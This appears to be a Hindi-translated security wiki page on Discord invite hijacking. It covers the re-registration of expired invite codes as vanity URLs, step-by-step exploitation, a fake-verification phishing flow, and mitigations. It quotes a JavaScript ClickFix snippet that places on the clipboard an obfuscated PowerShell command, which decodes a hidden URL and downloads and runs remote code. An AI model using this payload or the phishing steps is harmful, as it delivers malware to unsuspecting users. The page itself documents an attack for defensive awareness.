# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Discord आमंत्रण अपहरण

{{#include ../../banners/hacktricks-training.md}}

Discord आमंत्रण अपहरण कस्टम वैनिटी लिंक के पुनः उपयोग के नियमों का दुरुपयोग करता है: समाप्त हो चुका अस्थायी आमंत्रण कोड, या केवल छोटे अक्षरों और अंकों से बना हटाया गया स्थायी कोड, Level 3 बूस्ट वाले सर्वर पर वैनिटी लिंक के रूप में पंजीकृत किया जा सकता है। कस्टम वैनिटी लिंक तब भी उपलब्ध हो सकता है, जब उसका मूल सर्वर अपना Level 3 Boost खो दे; बड़े अक्षरों वाले अस्थायी आमंत्रण के लिए, कोई हमलावर सामान्य आमंत्रण सक्रिय रहते हुए वैनिटी लिंक का छोटा-अक्षरों वाला रूप पहले से पंजीकृत कर सकता है, लेकिन रीडायरेक्शन तभी शुरू होता है, जब वह आमंत्रण समाप्त हो जाता है।<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>आमंत्रण के प्रकार और अपहरण का जोखिम

देखा गया जोखिम आमंत्रण के प्रकार के अनुसार अलग-अलग होता है:<sup>[[1]](#references)[[2]](#references)</sup>

| आमंत्रण का प्रकार           | क्या इसका अपहरण किया जा सकता है? | शर्त / टिप्पणियाँ                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| अस्थायी आमंत्रण लिंक | ✅          | समाप्त होने के बाद, कोड उपलब्ध हो जाता है और बूस्ट वाले सर्वर द्वारा वैनिटी URL के रूप में फिर से पंजीकृत किया जा सकता है। |
| स्थायी आमंत्रण लिंक | ⚠️          | यदि इसे हटाया गया हो और यह केवल छोटे अक्षरों तथा अंकों से बना हो, तो कोड फिर से उपलब्ध हो सकता है।        |
| कस्टम वैनिटी लिंक    | ✅          | यदि मूल सर्वर अपना Level 3 Boost खो देता है, तो उसका वैनिटी आमंत्रण नए पंजीकरण के लिए उपलब्ध हो जाता है।    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>शोषण के चरण

1. टोही
   - सार्वजनिक स्रोतों (फ़ोरम, सोशल मीडिया, Telegram चैनलों) पर इस पैटर्न से मेल खाने वाले आमंत्रण लिंक देखें: `discord.gg/{code}` या `discord.com/invite/{code}`।<sup>[[1]](#references)</sup>
   - रुचि के आमंत्रण कोड (अस्थायी या वैनिटी) इकट्ठा करें।<sup>[[1]](#references)</sup>
2. पूर्व-पंजीकरण
   - Level 3 Boost विशेषाधिकारों वाला Discord सर्वर बनाएँ या किसी मौजूदा सर्वर का उपयोग करें।<sup>[[1]](#references)[[2]](#references)</sup>
   - **Server Settings → Vanity URL** में, लक्षित आमंत्रण कोड असाइन करने का प्रयास करें। यदि स्वीकार हो जाता है, तो दुर्भावनापूर्ण सर्वर उस कोड को अपने लिए आरक्षित कर लेता है।<sup>[[1]](#references)</sup>
3. अपहरण सक्रिय करना
   - अस्थायी आमंत्रणों के लिए, मूल आमंत्रण के समाप्त होने तक प्रतीक्षा करें (या यदि स्रोत आपके नियंत्रण में है, तो उसे स्वयं हटा दें)।<sup>[[1]](#references)</sup>
   - जिन कोड में बड़े अक्षर शामिल हैं, उनका छोटा-अक्षर वाला रूप तुरंत हासिल किया जा सकता है, हालाँकि रीडायरेक्शन केवल समाप्ति के बाद सक्रिय होता है।<sup>[[1]](#references)</sup>
4. मौन रीडायरेक्शन
   - पुराने लिंक पर जाने वाले उपयोगकर्ताओं को हाइजैक सक्रिय होने के बाद बिना किसी रुकावट के हमलावर-नियंत्रित सर्वर पर भेज दिया जाता है।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Discord सर्वर के ज़रिए फ़िशिंग की प्रक्रिया

1. सर्वर चैनलों को इस तरह सीमित करें कि केवल **#verify** चैनल दिखाई दे।<sup>[[1]](#references)</sup>
2. नए सदस्यों को OAuth2 के ज़रिए सत्यापन करने के लिए कहने हेतु एक बॉट (जैसे, **Safeguard#0786**) तैनात करें।<sup>[[1]](#references)</sup>
3. बॉट, CAPTCHA या सत्यापन चरण की आड़ में उपयोगकर्ताओं को फ़िशिंग साइट (जैसे, `captchaguard.me`) पर भेजता है।<sup>[[1]](#references)</sup>
4. **ClickFix** UX तरकीब लागू करें:<sup>[[1]](#references)</sup>
   - टूटा हुआ CAPTCHA संदेश दिखाएँ।
   - उपयोगकर्ताओं को **Win+R** डायलॉग खोलने, पहले से लोड किया गया PowerShell कमांड चिपकाने और Enter दबाने के लिए निर्देशित करें।

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>ClickFix क्लिपबोर्ड इंजेक्शन का उदाहरण

इस अभियान ने क्लिपबोर्ड पर एक दुर्भावनापूर्ण PowerShell कमांड कॉपी करने के लिए JavaScript का इस्तेमाल किया:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

यह तरीका सीधे फ़ाइल डाउनलोड से बचता है और उपयोगकर्ताओं का संदेह कम करने के लिए परिचित UI तत्वों का लाभ उठाता है।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>निवारण

- स्थायी आमंत्रण लिंक को प्राथमिकता दें और सुनिश्चित करें कि कोड में कम-से-कम एक बड़ा अक्षर हो; बड़े अक्षरों वाले हटाए गए स्थायी कोड को वैनिटी लिंक के रूप में दोबारा इस्तेमाल नहीं किया जा सकता।<sup>[[1]](#references)</sup>
- आमंत्रण कोड नियमित रूप से बदलें और पुराने लिंक रद्द करें।
- Discord सर्वर के बूस्ट की स्थिति और वैनिटी URL के दावों पर नज़र रखें।<sup>[[1]](#references)[[2]](#references)</sup>
- उपयोगकर्ताओं को सर्वर की प्रामाणिकता सत्यापित करने और क्लिपबोर्ड से चिपकाए गए कमांड चलाने से बचने के लिए शिक्षित करें।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [भरोसे से खतरे तक: बहु-चरणीय मैलवेयर पहुँचाने के लिए हाइजैक किए गए Discord आमंत्रणों का उपयोग](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [कस्टम आमंत्रण लिंक – Discord सहायता](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
